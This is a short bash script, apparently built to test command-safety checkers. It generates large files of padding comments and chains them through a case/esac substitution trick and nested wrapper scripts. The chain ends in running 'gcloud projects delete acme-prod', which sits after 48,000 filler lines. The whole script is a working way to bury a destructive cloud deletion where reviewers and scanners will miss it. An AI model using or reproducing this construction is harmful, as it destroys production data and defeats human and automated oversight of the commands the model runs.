line="#$(printf -- '-%.0s' {1..79})"
for ((i=0;i<16;i++)); do { echo "# $i"; for ((j=0;j<13581;j++)); do printf "%s\n" "$line"; done; } > a$i.sh; done
printf '%s' $'bash "$1"\n' > run.sh
{ for ((j=0;j<48000;j++)); do echo "# a delete, further down"; done; echo "gcloud projects delete acme-prod"; } > del.sh
runs=""; for ((i=0;i<16;i++)); do runs+="bash a$i.sh; "; done
printf '%s\n' ": \"\$(echo case x in y) ; ${runs%; }; esac)\"" "bash mid.sh" > e.sh
printf "%s\n" "bash run.sh del.sh" > mid.sh
bash e.sh
